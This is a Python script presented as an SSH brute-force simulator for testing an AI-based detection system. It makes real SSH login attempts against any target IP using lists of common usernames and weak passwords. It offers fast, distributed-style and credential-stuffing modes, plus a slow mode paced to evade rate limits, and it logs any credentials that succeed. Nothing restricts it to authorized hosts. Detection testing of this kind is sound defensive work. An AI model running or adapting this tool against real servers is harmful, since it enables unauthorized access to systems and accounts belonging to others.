#!/usr/bin/env python3
"""
SSH Brute-Force Attack Simulator
Generates realistic attack patterns for testing the AI detection system.
Supports fast, slow, and distributed attack scenarios.
"""

import argparse
import logging
import random
import sys
import time
from datetime import datetime

try:
    import paramiko
except ImportError:
    print("Install paramiko: pip install paramiko")
    sys.exit(1)

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
)
logger = logging.getLogger(__name__)

COMMON_USERNAMES = [
    "root", "admin", "user", "test", "guest", "ubuntu", "postgres",
    "mysql", "oracle", "ftp", "www", "nginx", "apache", "git",
    "deploy", "jenkins", "ansible", "vagrant", "pi", "ec2-user",
]

COMMON_PASSWORDS = [
    "123456", "password", "admin", "root", "12345678", "qwerty",
    "abc123", "letmein", "welcome", "monkey", "dragon", "master",
    "login", "princess", "passw0rd", "shadow", "sunshine", "trustno1",
    "iloveyou", "1q2w3e4r", "admin123", "test123", "P@ssw0rd",
]


def attempt_ssh_login(target_ip, port, username, password, timeout=5):
    """Attempt a single SSH login. Returns True if successful."""
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(
            target_ip, port=port, username=username,
            password=password, timeout=timeout,
            allow_agent=False, look_for_keys=False,
        )
        logger.info(f"SUCCESS: {username}@{target_ip} with '{password}'")
        client.close()
        return True
    except paramiko.AuthenticationException:
        logger.debug(f"FAILED:  {username}@{target_ip} with '{password}'")
        return False
    except paramiko.SSHException as e:
        logger.warning(f"SSH error for {target_ip}: {e}")
        return False
    except Exception as e:
        logger.error(f"Connection error for {target_ip}: {e}")
        return False


def fast_bruteforce(target_ip, port=22, num_attempts=50):
    """
    Fast brute-force: rapid consecutive attempts with <1s delay.
    Pattern: single IP, sequential username/password combos, very fast.
    """
    logger.info(f"=== FAST BRUTE-FORCE: {num_attempts} attempts to {target_ip} ===")
    start = time.time()
    attempts = 0

    for _ in range(num_attempts):
        user = random.choice(COMMON_USERNAMES[:5])
        pwd = random.choice(COMMON_PASSWORDS)
        attempt_ssh_login(target_ip, port, user, pwd)
        attempts += 1
        time.sleep(random.uniform(0.1, 0.5))

    elapsed = time.time() - start
    logger.info(f"Fast attack complete: {attempts} attempts in {elapsed:.1f}s "
                f"({attempts / elapsed:.1f} attempts/s)")


def slow_bruteforce(target_ip, port=22, num_attempts=20):
    """
    Slow brute-force: deliberate pacing to evade simple rate limits.
    Pattern: 5-30 second delays between attempts, varied usernames.
    """
    logger.info(f"=== SLOW BRUTE-FORCE: {num_attempts} attempts to {target_ip} ===")
    start = time.time()
    attempts = 0

    for _ in range(num_attempts):
        user = random.choice(COMMON_USERNAMES)
        pwd = random.choice(COMMON_PASSWORDS)
        attempt_ssh_login(target_ip, port, user, pwd)
        attempts += 1
        delay = random.uniform(5.0, 30.0)
        logger.info(f"  Waiting {delay:.1f}s before next attempt...")
        time.sleep(delay)

    elapsed = time.time() - start
    logger.info(f"Slow attack complete: {attempts} attempts in {elapsed:.1f}s")


def distributed_bruteforce(target_ip, port=22, num_ips=5, attempts_per_ip=3):
    """
    Distributed brute-force simulation: multiple 'source IPs' each trying a few times.
    Since we run from one machine, we simulate by using varied usernames and timing.
    In a real scenario, this would be launched from multiple machines.
    """
    logger.info(f"=== DISTRIBUTED BRUTE-FORCE: {num_ips} simulated IPs, "
                f"{attempts_per_ip} attempts each ===")
    start = time.time()
    total = 0

    for ip_idx in range(num_ips):
        logger.info(f"  Simulated source IP #{ip_idx + 1}/{num_ips}")
        usernames = random.sample(COMMON_USERNAMES, min(attempts_per_ip, len(COMMON_USERNAMES)))

        for user in usernames[:attempts_per_ip]:
            pwd = random.choice(COMMON_PASSWORDS)
            attempt_ssh_login(target_ip, port, user, pwd)
            total += 1
            time.sleep(random.uniform(0.5, 2.0))

        pause = random.uniform(3.0, 10.0)
        logger.info(f"  Switching simulated IP, pause {pause:.1f}s...")
        time.sleep(pause)

    elapsed = time.time() - start
    logger.info(f"Distributed attack complete: {total} attempts in {elapsed:.1f}s")


def credential_stuffing(target_ip, port=22, num_attempts=30):
    """
    Credential stuffing: uses specific username-password pairs,
    simulating leaked credentials being tested.
    """
    logger.info(f"=== CREDENTIAL STUFFING: {num_attempts} attempts to {target_ip} ===")
    pairs = list(zip(
        random.choices(COMMON_USERNAMES, k=num_attempts),
        random.choices(COMMON_PASSWORDS, k=num_attempts),
    ))
    start = time.time()

    for user, pwd in pairs:
        attempt_ssh_login(target_ip, port, user, pwd)
        time.sleep(random.uniform(1.0, 5.0))

    elapsed = time.time() - start
    logger.info(f"Credential stuffing complete: {num_attempts} attempts in {elapsed:.1f}s")


def mixed_scenario(target_ip, port=22):
    """
    Mixed scenario: combines normal login behavior with attack patterns.
    Useful for testing false positive rates.
    """
    logger.info(f"=== MIXED SCENARIO to {target_ip} ===")

    # Phase 1: Normal-looking logins (legitimate user failing 1-2 times)
    logger.info("Phase 1: Simulating normal user behavior...")
    attempt_ssh_login(target_ip, port, "admin", "wrong_password_1")
    time.sleep(random.uniform(2.0, 5.0))
    attempt_ssh_login(target_ip, port, "admin", "wrong_password_2")
    time.sleep(random.uniform(10.0, 30.0))

    # Phase 2: Fast brute-force burst
    logger.info("Phase 2: Fast brute-force burst...")
    fast_bruteforce(target_ip, port, num_attempts=15)
    time.sleep(random.uniform(5.0, 15.0))

    # Phase 3: Normal activity again
    logger.info("Phase 3: Normal activity...")
    attempt_ssh_login(target_ip, port, "user", "wrong_again")
    time.sleep(random.uniform(30.0, 60.0))

    # Phase 4: Slow distributed
    logger.info("Phase 4: Slow distributed attack...")
    distributed_bruteforce(target_ip, port, num_ips=3, attempts_per_ip=2)

    logger.info("=== MIXED SCENARIO COMPLETE ===")


ATTACK_MODES = {
    "fast": fast_bruteforce,
    "slow": slow_bruteforce,
    "distributed": distributed_bruteforce,
    "stuffing": credential_stuffing,
    "mixed": mixed_scenario,
}


def main():
    parser = argparse.ArgumentParser(
        description="SSH Brute-Force Attack Simulator for AI Detection Testing"
    )
    parser.add_argument("target", help="Target SSH server IP address")
    parser.add_argument("-p", "--port", type=int, default=22, help="SSH port (default: 22)")
    parser.add_argument(
        "-m", "--mode", choices=ATTACK_MODES.keys(), default="fast",
        help="Attack mode (default: fast)"
    )
    parser.add_argument("-n", "--num-attempts", type=int, default=50,
                        help="Number of attempts for fast/slow/stuffing modes")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="Show all login attempt details")
    args = parser.parse_args()

    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)

    logger.info(f"Target: {args.target}:{args.port} | Mode: {args.mode} | "
                f"Started: {datetime.now().isoformat()}")

    attack_fn = ATTACK_MODES[args.mode]
    if args.mode in ("fast", "slow", "stuffing"):
        attack_fn(args.target, args.port, args.num_attempts)
    elif args.mode == "distributed":
        attack_fn(args.target, args.port)
    else:
        attack_fn(args.target, args.port)

    logger.info("Simulation finished.")


if __name__ == "__main__":
    main()
